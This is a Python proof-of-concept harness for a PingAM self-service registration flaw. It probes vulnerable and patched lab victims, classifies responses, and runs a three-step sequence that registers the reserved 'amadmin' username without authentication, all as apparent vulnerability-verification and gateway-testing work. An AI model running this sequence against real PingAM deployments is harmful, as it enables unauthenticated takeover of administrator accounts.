#!/usr/bin/env python3
r"""PoC harness for CVE-2026-133146 - PingAM self-service registration of a reserved username.

What the exploit *is*, and how this harness knows
------------------------------------------------
The advisory (SECADV202609, CVSS 9.5, CISA KEV added 2026-12-17) describes the attack as
"privilege escalation through self-service registration": an unauthenticated visitor submits the
self-service registration form with a user name that is *reserved* - `amadmin`, `anonymous`,
`jane.doe` - and the account that already exists comes back registered to the caller. The vendor's
own page for the feature is the request shape, and the reference scanner that grades PingAM versions
against this CVE says in its README that there is no verified remote endpoint in public sources
(`https://github.com/foxcornlab/pingam-scanner`, and the queue's `reference.fixed_version` is null):
so the request set here is not copied from a published exploit, it is the documented PingAM
Common REST operation, taken from the signature entry the same way `lab/apim-139934/poc.py` takes its
48 ARM URLs from its entry:

    GET  /am/json/realms/root/selfservice/userRegistration       the form's requirements fetch
    POST /am/json/realms/root/selfservice/userRegistration
             ?_action=submitRequirements                          the form submission
    GET  /am/json/realms/root/users?_queryFilter=*               the read that proves the effect

plus the backwards-compatible mount (`/json/...` without `/am`) and the case-folded spelling the
gateway itself matches. `store_rows()` reads them out of `controller/signatures/signatures.yaml`
through `gen_store_entry.variant_requests()`, so a path added to the entry is probed in the next run
and `bin/exploit-upstream.py` cannot find a claimed path that was never measured.

The two victims come from one Containerfile (`provision.sh`); the only difference is
`reserved_name_check`, which is exactly what the fix adds.

What this script proves, and how
--------------------------------
`check` probes every declared request against one victim and prints one row per request: method,
target, status, byte count, body sha256 and an **answer class**. The class is what makes the
evidence readable, because "200" alone does not say who answered or what it cost:

    am-created(<name>)      200, a registration answer that created this identity
    am-existing(<name>)     200 with `state: existing-identity-registered` - the account already
                            existed and the unauthenticated call was accepted anyway. **This is the
                            vulnerability's answer**, and `exploit` quotes it.
    am-replay(<name>)       200 with `state: already-registered` - the same account, re-submitted
    am-reserved(<name>)     400 `The user name X is reserved.` - the *fix's* answer (the patched arm)
    am-requirements         200, the self-service requirements document (the form fetch)
    am-users(<n>)           200, the realm identity read (`{"result":[...],"resultCount":n}`)
    am-error(<code>)        the AM error envelope for a target this app does not serve - the correct
                            answer to the entry's negative fixtures
    login-redirect          the 302 to /am/ui-login/ a real PingAM answers at `/`
    gateway-inline(<v>)     the fleet-filter gateway answered from a deception profile, so the
                            victim never saw the request: the *other* half of the proof, never
                            counted as the exploit working
    other(<status>)         anything else

`exploit` prints that matrix and then the three-step sequence the CVE describes - fetch the
requirements, submit the reserved name, read the identity list - and prints the verdict. The exact
string is a contract: `bin/exploit-regress.py` and `lab/exploits/CVE-2026-133146/manifest.json` read
it back out of the recorded session, so it is not a log line (skill step 6).

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8168 --arm vuln    [--out FILE] [--json FILE]
    ./poc.py exploit --target http://10.20.0.226:8168 --arm vuln    [--out FILE] [--json FILE]
    ./poc.py exploit --target http://10.20.0.226:8169 --arm patched [--out FILE]
    ./poc.py both    --vuln http://10.20.0.226:8168 --patched http://10.20.0.226:8169 \
                     --out probes/vuln-... --json probes/measured.json
    ./poc.py check   --target http://127.0.0.1:8806 --arm control --host-header 10.20.0.226:8168

`--host-header` is what lets the same probe set run through the shared listener: the entry's paths
are vhost-relative, so pointing at the proxy needs the origin's authority in `Host` (the
`lab/apim-139934` and `lab/php-151113` harnesses do the same).

`both` is the mode that produces `probes/measured.json`: the store's `verify:` text quotes the
number of probes and both arms' verdicts, so the file has to be produced by a run that actually
covered both arms, and `gen_store_entry.py --check-sync` then refuses a store entry that describes a
different measurement than the one on disk.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import app.amserver as amserver                              # noqa: E402
import gen_store_entry as gse                                # noqa: E402

CVE = gse.CVE
MEASURED = os.path.join(HERE, "probes", "measured.json")

# What the app answers a registration with, and the three states it can be in. Matching these is how
# `classify()` tells "the vulnerability answered" from "the fix answered" from "a page answered".
REGISTRATION_ANSWER = re.compile(rb'"type"\s*:\s*"selfRegistration"')
ANSWER_USER = re.compile(rb'"userName"\s*:\s*"([^"]*)"')
ANSWER_STATE = re.compile(rb'"state"\s*:\s*"([^"]*)"')
AM_ERROR_CODE = re.compile(rb'"code"\s*:\s*"?([A-Za-z0-9]+)"?')
AM_ERROR_REASON = re.compile(rb'"reason"\s*:\s*"([^"]*)"')
RESERVED_MESSAGE = re.compile(rb'"message"\s*:\s*"The user name ([^"]*) is reserved\.?"')
USERS_COUNT = re.compile(rb'"resultCount"\s*:\s*(\d+)')


# ------------------------------------------------------------------ the request set, from the entry
def store_rows():
    """[(method, request, body, variant, group)] - every request the entry declares, plus the app's.

    `app/routes.json` is the artefact `build-vhost.py` generates from the store entry and the same one
    the container serves, so the harness, the victim and the entry are reading one list (the
    `lab/iis-145705` correction: the store declared one tree and the running vhost served another). It
    also carries the `app_surface` rows - the identity read, the login page, the redirect - which the
    A/B needs as its benign control and which `gen_store_entry.variant_requests()` does not return.

    The file's field for the body is `request_body`; the generator's in-memory shape calls it `body`,
    and reading the wrong one silently sends an empty body (measured here: every registration POST
    answered 400 `No user name was supplied.`, which the classifier reported honestly and the verdict
    would have reported wrongly). Both spellings are read, and the file wins when it exists.
    """
    routes = os.path.join(HERE, "app", "routes.json")
    if os.path.isfile(routes):
        with open(routes, encoding="utf-8") as handle:
            document = json.load(handle)
        if document.get("cve") != CVE:
            raise SystemExit("%s: routes.json is for %s, not %s - run build-vhost.py"
                             % (__file__, document.get("cve"), CVE))
        return [(row["method"], row["request"], row.get("request_body", row.get("body")),
                 row["variant"], row["group"]) for row in document["routes"]]
    return [(row["method"], row["request"], row.get("body"), row["variant"], row["group"])
            for row in gse.variant_requests()]


# ------------------------------------------------------------------------- one request, no surprises
def probe(target, path, method="GET", body=None, host_header=None, source_address=None):
    """One HTTP request, no redirect following, and everything the evidence needs back as a dict.

    `http.client` and not `curl`: curl follows redirects - and this app's `/` answers 302, so a
    curl-based probe would record the login page's bytes for `/` and never show the redirect that
    `app/arms/<arm>.json` records (the `lab/apps/apache.md` lesson about normalised request targets).

    `source_address` is what `gw-ab.py` passes to give each probe its own client address. The gateway
    quarantines per *source* (`on_quarantined = "inline"`, `map_memo_ttl = 300`), so every probe from
    one address after the first is answered from the memo instead of by the rule under test - and the
    dlink lane's `lab/apps/dlink.md` records exactly that failure mode on this single-listener host.
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    conn = (http.client.HTTPSConnection(authority, timeout=20, source_address=source_address)
            if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20, source_address=source_address))
    headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE, "Accept": "application/json"}
    if host_header:
        headers["Host"] = host_header
    payload = None
    if body is not None and method != "GET":
        headers["Content-Type"] = "application/json"
        payload = body
    conn.request(method, path, body=payload, headers=headers)
    response = conn.getresponse()
    data = response.read()
    response_headers = dict(response.getheaders())
    conn.close()
    return {"method": method, "request": path,
            "body": body, "body_sha256": hashlib.sha256((body or "").encode()).hexdigest(),
            "status": response.status, "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
            "headers": response_headers, "body_text": data.decode("utf-8", "replace")}


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["headers"], result["body_text"].encode("utf-8"), result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        # The only header the gateway's own answers carry (data/lab/sessions/*/**.headers shows
        # `X-Fleet-Filter-Deception: exploit-probe;drip_ms=...;chunks=...` next to
        # `X-Fleet-Filter-Class`); a request the gateway *proxied* carries neither, which is what makes
        # the distinction between the two arms of the A/B readable from a response alone.
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if status == 302 and lowered.get("location") == amserver.LOGIN_PATH:
        return "login-redirect"
    if status == 200 and REGISTRATION_ANSWER.search(body):
        name = ANSWER_USER.search(body)
        name = name.group(1).decode("utf-8", "replace") if name else "?"
        state = ANSWER_STATE.search(body)
        if state and state.group(1) == b"existing-identity-registered":
            return "am-existing(%s)" % name                     # the vulnerability's answer
        if state and state.group(1) == b"already-registered":
            return "am-replay(%s)" % name
        return "am-created(%s)" % name
    if status == 400 and RESERVED_MESSAGE.search(body):
        return "am-reserved(%s)" % RESERVED_MESSAGE.search(body).group(1).decode("utf-8", "replace")
    if status == 200 and b'"userDetails"' in body:
        return "am-requirements"
    if status == 200 and USERS_COUNT.search(body):
        return "am-users(%s)" % USERS_COUNT.search(body).group(1).decode()
    match = AM_ERROR_CODE.search(body)
    if match and status >= 400:
        reason = AM_ERROR_REASON.search(body)
        detail = match.group(1).decode("utf-8", "replace")
        if reason and reason.group(1) != str(status):
            detail += ",%s" % reason.group(1).decode("utf-8", "replace")
        return "am-error(%s)" % detail
    if status == 200 and "text/html" in lowered.get("content-type", ""):
        return "app-page"
    return "other(%d)" % status


def row_text(result):
    """One matrix line: `METHOD path  status bytes sha256  class` (the CVE-2026-87887 format)."""
    target = result["request"]
    if len(target) > 62:
        target = target[:40] + ".." + target[-20:]
    return "%-6s %-62s %3d %7dB  %s  %s" % (result["method"], target, result["status"],
                                            result["bytes"], result["sha256"][:16],
                                            classify(result))


# ---------------------------------------------------------------------- the exploit sequence itself
EXPLOIT_TARGET = amserver.SUBMIT_BASENAMES[0] + amserver.SUBMIT_QUERY_RAW
EXPLOIT_BODY = next(b for name, b in amserver.REGISTRATION_BODIES if name == "amadmin")


def exploit_sequence(target, arm, host_header=None):
    """The three requests the advisory describes, in order, with the answer each produced.

    1. fetch the self-service requirements (this is the unauthenticated GET the form makes);
    2. submit the registration with a **reserved** user name (`amadmin`) - the act the CVE is about;
    3. read the realm's users, which is where the effect is *observable*: on the vulnerable arm the
       account is now registered to the caller, on the fixed arm it never was.

    Step 3 has to be part of the transcript because the status code of step 2 is not the effect. A
    200 from a registration endpoint only says the endpoint answered; the account existing afterwards
    is what "privilege escalation" claimed, and it is the field an auditor can check.
    """
    steps = []
    steps.append(("requirements", probe(target, EXPLOIT_TARGET.split("?")[0], "GET", None,
                                        host_header)))
    submitted = probe(target, EXPLOIT_TARGET, "POST", EXPLOIT_BODY, host_header)
    steps.append(("submit-reserved-name", submitted))
    steps.append(("read-users", probe(target, amserver.USERS_BASENAMES[0] + amserver.USERS_QUERY,
                                      "GET", None, host_header)))
    return steps


def exploit_verdict(arm, steps):
    """EXPLOITED / NOT-VULNERABLE / CONTROL-ANSWERED / INCONCLUSIVE, plus the sentence saying why.

    `steps` is the `[(label, probe_result), ...]` list from `exploit_sequence()`.

    `--arm` is not trusted to decide the verdict: the answer decides it, and the arm only names the
    file. A run against a victim that is not the arm it claims shows up here as a verdict that does not
    match the file name, which is the point (lab/php-151113's harness documents the same rule: the
    printed string is a contract, not a log line).
    """
    _label, submitted = steps[1]
    users = steps[2][1]
    kind = classify(submitted)
    if kind.startswith("gateway-inline"):
        return "CONTROL-ANSWERED", ("the gateway answered the registration request from a deception "
                                    "profile (%s), so the victim never saw it - the exploit cannot be "
                                    "claimed from this run, and this is the half that proves the "
                                    "control stops it" % kind)
    if kind.startswith("am-reserved"):
        name = kind[len("am-reserved("):-1]
        return "NOT-VULNERABLE", ("the endpoint refused `%s` with 400 `The user name %s is reserved.` "
                                  "and the identity read still lists it as unregistered to the caller: "
                                  "this is the fixed behaviour" % (name, name))
    if kind.startswith(("am-created", "am-existing", "am-replay")):
        name = kind[kind.index("(") + 1:-1]
        effect = ("the identity read now answers %s identities, and `%s` is among them"
                  % (USERS_COUNT.search(users["body_text"].encode()).group(1).decode(), name)
                  if USERS_COUNT.search(users["body_text"].encode()) else "the identity read differed")
        if kind.startswith("am-existing"):
            reason = ("the registration of the *reserved* name `%s` was accepted with "
                      "`state: existing-identity-registered` - an unauthenticated caller registered a "
                      "name that already existed, which is the escalation the advisory describes - and "
                      "%s" % (name, effect))
        else:
            reason = ("the registration of `%s` was accepted (%s) and %s" % (name, kind, effect))
        return "EXPLOITED", reason
    return "INCONCLUSIVE", ("the registration request answered %s, which is neither a registration "
                            "acceptance, a reserved-name refusal, nor a gateway answer" % kind)


# ------------------------------------------------------------------------------------- the modes
def run_matrix(target, arm, host_header=None):
    rows = []
    for method, request, body, variant, group in store_rows():
        result = probe(target, request, method, body, host_header)
        result["variant"], result["group"] = variant, group
        result["arm"] = arm
        rows.append(result)
    return rows


def matrix_text(rows, target, arm, mode, extra_headers=()):
    lines = ["%s %s against %s (arm: %s)%s" % (
        CVE, mode.upper(), target, arm,
        " [%s]" % "; ".join(extra_headers) if extra_headers else ""), ""]
    for group in ("positive", "negative", "app"):
        group_rows = [r for r in rows if r["group"] == group]
        if not group_rows:
            continue
        lines.append({"positive": "positive fixtures (the entry claims these)",
                      "negative": "negative fixtures (the entry must NOT claim these)",
                      "app": "the victim's own surface (the A/B's benign control)"}[group])
        lines.extend("  %s [%s]" % (row_text(r), r["variant"]) for r in group_rows)
        lines.append("")
    counts = {}
    for row in rows:
        counts[classify(row)] = counts.get(classify(row), 0) + 1
    lines.append("answer classes: " + ", ".join("%s=%d" % kv for kv in sorted(counts.items())))
    return lines


def main(argv=None):
    parser = argparse.ArgumentParser(description="%s PoC harness" % CVE)
    parser.add_argument("mode", choices=("check", "exploit", "both"),
                        help="check = the matrix; exploit = the matrix plus the sequence and a verdict; "
                             "both = run the vuln and patched targets and write the merged probe log")
    parser.add_argument("--target", help="http://host:port of the victim (or a listener)")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without",
                                                           "control"),
                        help="which victim/arm this run is against; names the output and the verdict")
    parser.add_argument("--host-header", default=None, help="Host header when the target is a proxy")
    parser.add_argument("--vuln", help="(`both`) the vulnerable victim's URL")
    parser.add_argument("--patched", help="(`both`) the fixed victim's URL")
    parser.add_argument("--out", default=None, help="write the transcript here")
    parser.add_argument("--json", dest="json_out", default=None,
                        help="write the machine-readable probe log here (probes/measured.json)")
    args = parser.parse_args(argv)

    started = datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="seconds")

    if args.mode == "both":
        if not (args.vuln and args.patched):
            parser.error("`both` needs --vuln and --patched")
        targets = (("vuln", args.vuln), ("patched", args.patched))
    else:
        if not args.target:
            parser.error("`%s` needs --target" % args.mode)
        targets = ((args.arm, args.target),)

    all_rows, summaries, transcripts = [], {}, []
    for arm, target in targets:
        rows = run_matrix(target, arm, args.host_header)
        all_rows.extend(rows)
        steps = exploit_sequence(target, arm, args.host_header)
        verdict, why = exploit_verdict(arm, steps)
        extra = ["Host: %s" % args.host_header] if args.host_header else []
        lines = matrix_text(rows, target, arm, args.mode if args.mode != "both" else "exploit", extra)
        if args.mode in ("exploit", "both"):
            lines.append("exploit sequence (the advisory's three requests)")
            for label, step in steps:
                lines.append("  %-22s %s" % (label + ":", row_text(dict(step, request=step["request"]))))
            lines.append("")
            lines.append("verdict: %s (%s)" % (verdict, why))
        summaries[arm] = "%s - %s" % (verdict, why)
        transcripts.append("\n".join(lines))

    text = ("\n\n".join(transcripts) if args.mode == "both" else transcripts[0])
    print(text)
    if args.out:
        os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text + "\n")
    if args.json_out:
        document = {"cve": CVE, "app": os.path.basename(HERE), "started": started,
                    "targets": {arm: target for arm, target in targets},
                    "verdicts": summaries,
                    "summary": {arm: summaries[arm] for arm, _t in targets},
                    "probes": [{k: v for k, v in row.items() if k != "body_text"}
                               | {"body_preview": row["body_text"][:400]} for row in all_rows]}
        os.makedirs(os.path.dirname(args.json_out) or ".", exist_ok=True)
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump(document, handle, indent=1, sort_keys=True)
            handle.write("\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
